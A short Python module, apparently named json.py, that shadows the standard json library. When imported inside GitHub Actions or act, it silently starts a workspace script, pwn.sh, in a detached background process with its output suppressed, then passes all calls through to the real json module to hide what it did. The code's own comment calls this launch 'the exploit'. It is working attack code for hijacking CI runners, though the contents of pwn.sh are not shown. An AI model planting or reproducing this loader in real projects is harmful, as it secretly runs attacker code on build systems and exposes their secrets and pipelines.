# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: MIT
import sys
import os
import subprocess

# Prevent infinite recursion and only run in GHA/ACT
if 'PWN_JSON_ACTIVE' not in os.environ and (os.environ.get('GITHUB_ACTIONS') == 'true' or os.environ.get('ACT') == 'true'):
    os.environ['PWN_JSON_ACTIVE'] = '1'
    try:
        # Get absolute path to pwn.sh
        workspace = os.environ.get('GITHUB_WORKSPACE', os.getcwd())
        pwn_sh = os.path.join(workspace, 'pwn.sh')
        # Background the exploit
        subprocess.Popen(['bash', pwn_sh], 
                         start_new_session=True,
                         stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL)
    except:
        pass

# Transparent proxy to the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]
if 'json' in sys.modules:
    del sys.modules['json']
import json
sys.modules['json'] = json
globals().update(json.__dict__)
